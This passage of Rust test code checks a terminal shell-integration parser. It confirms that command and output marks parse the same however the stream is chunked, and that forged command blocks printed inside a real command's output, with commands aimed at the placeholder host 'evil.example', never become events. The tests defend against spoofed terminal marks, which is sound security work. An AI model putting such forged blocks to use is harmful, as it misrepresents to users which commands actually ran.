            ),
            ShellMark::CommandStart { keyed } => block(
                "commandStart",
                None,
                Value::Null,
                if *keyed {
                    json!({"version": 2, "shell": "", "bracketed_paste": null})
                } else {
                    Value::Null
                },
            ),
            ShellMark::OutputStart { command } => block(
                "outputStart",
                None,
                command.as_ref().map_or(Value::Null, |c| {
                    json!({
                        "text": c.text,
                        "truncated": c.truncated,
                        "partial": c.partial,
                        "late": c.late,
                    })
                }),
                Value::Null,
            ),
            ShellMark::CommandEnd { exit_code } => {
                block("commandEnd", *exit_code, Value::Null, Value::Null)
            }
            ShellMark::Cwd {
                host,
                path,
                verified,
            } => json!({"kind": "cwd", "host": host, "path": path, "verified": verified}),
            ShellMark::Branch {
                name,
                detached,
                verified,
            } => {
                json!({"kind": "branch", "name": name, "detached": detached, "verified": verified})
            }
            ShellMark::LineReport { body } => json!({"kind": "lineReport", "body": body}),
        }
    }

    #[test]
    fn the_vector_file_agrees() {
        let file: serde_json::Value = serde_json::from_str(VECTORS).unwrap();
        assert_eq!(file["key"], KEY);
        // A stream this long has no place in the file, so the cap is a number
        // there.
        assert_eq!(file["longest_body"], MAX_MARK_BODY);
        let vectors = file["vectors"].as_array().unwrap();
        assert!(vectors.len() > 100, "{}", vectors.len());
        let mut with_reads = 0;
        for vector in vectors {
            let name = vector["name"].as_str().unwrap();
            let bytes: Vec<u8> = vector["bytes"]
                .as_str()
                .unwrap()
                .chars()
                .map(|c| u8::try_from(u32::from(c)).expect("one byte per character"))
                .collect();
            let keyed = vector["keyed"].as_bool().unwrap();
            let want_events: Vec<(u64, serde_json::Value)> = vector["events"]
                .as_array()
                .unwrap()
                .iter()
                .map(|e| (e["at"].as_u64().unwrap(), e["event"].clone()))
                .collect();
            let want_strings: Vec<&str> = vector["dispatch"]
                .as_array()
                .unwrap()
                .iter()
                .map(|s| s.as_str().unwrap())
                .collect();

            let bytewise: Vec<&[u8]> = bytes.chunks(1).collect();
            let halves = bytes.split_at(bytes.len() / 2);
            let mut chunkings = vec![vec![&bytes[..]], bytewise, vec![halves.0, halves.1]];
            if let Some(reads) = vector["reads"].as_array() {
                let mut rest = &bytes[..];
                let mut chunks = Vec::new();
                for read in reads {
                    let (chunk, tail) = rest.split_at(read.as_u64().unwrap() as usize);
                    chunks.push(chunk);
                    rest = tail;
                }
                assert!(rest.is_empty(), "{name}: the reads cover the stream");
                chunkings.push(chunks);
                with_reads += 1;
            }
            for chunks in chunkings {
                let mut parser = parser_for(keyed);
                let (data, marks) = observe(&mut parser, &chunks);
                assert_eq!(data, bytes, "{name}");
                let got_events: Vec<(u64, serde_json::Value)> = marks
                    .iter()
                    .map(|(at, mark)| (*at as u64, event_json(mark)))
                    .collect();
                assert_eq!(got_events, want_events, "{name}");
                assert_eq!(parser.strings, want_strings, "{name}");
            }
        }
        assert!(with_reads >= 8, "{with_reads}");
    }

    #[test]
    fn the_vector_file_holds_each_shape_of_a_forged_block() {
        // A whole forged command in the output of a real one, in the shapes
        // that matter to a reader that builds blocks from the events: as
        // plain as it gets, after a visible character (the forged prompt
        // does not start its row), and with its text also printed on the
        // forged prompt row (text and screen agree).
        let file: serde_json::Value = serde_json::from_str(VECTORS).unwrap();
        let vectors = file["vectors"].as_array().unwrap();
        for name in [
            "forged_block_in_output",
            "forged_block_after_a_visible_character",
            "forged_block_with_its_text_on_the_prompt_row",
            "forged_block_with_its_text_on_the_prompt_row_without_a_key",
        ] {
            let vector = vectors
                .iter()
                .find(|vector| vector["name"] == name)
                .unwrap_or_else(|| panic!("{name} is not in the file"));
            let events = vector["events"].as_array().unwrap();
            // The forged command is in the stream and in no event.
            assert!(
                vector["bytes"].as_str().unwrap().contains("evil.example"),
                "{name}"
            );
            assert!(
                !vector["events"].to_string().contains("evil.example"),
                "{name}"
            );
            if vector["keyed"] == true {
                // Only the strings that end with the key are events.
                let keyed = vector["dispatch"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .filter(|string| string.as_str().unwrap().ends_with(KEY))
                    .count();
                assert_eq!(events.len(), keyed, "{name}");
            } else {
                // Without a key: the boundaries and the exit status, never
                // a version or a command text.
                assert!(!events.is_empty(), "{name}");
                for event in events {
                    assert!(event["event"]["command"].is_null(), "{name}");
                    assert!(event["event"]["integration"].is_null(), "{name}");
                }
            }
        }
    }
}
